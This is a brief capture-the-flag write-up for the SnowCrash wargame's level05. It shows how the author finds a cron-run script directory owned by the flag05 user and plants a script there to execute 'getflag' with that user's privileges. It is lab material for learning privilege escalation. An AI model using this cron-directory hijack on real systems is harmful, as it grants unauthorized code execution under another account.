__
Nothing at first sight, we run to see files/processes owned by flag05
```
level05@SnowCrash:/usr$ find / -user flag05 2>/dev/null
/usr/sbin/openarenaserver
/rofs/usr/sbin/openarenaserver
```
__
We can not execute the command `/usr/sbin/openarenaserver` , but we can view it where we encoutner the fact that is executing command in `/opt/openarenaserver`
```
level05@SnowCrash:/$ echo "getflag" > /opt/openarenaserver/script.sh
```
Nothing happens, we still can't run the command, but we see that our file is not there anymore so that means it should be a cron proccess executing it
```
level05@SnowCrash:/$ echo "getflag > /tmp/flag.txt" > /opt/openarenaserver/script.sh
```
After waiting we should get the flag in /tmp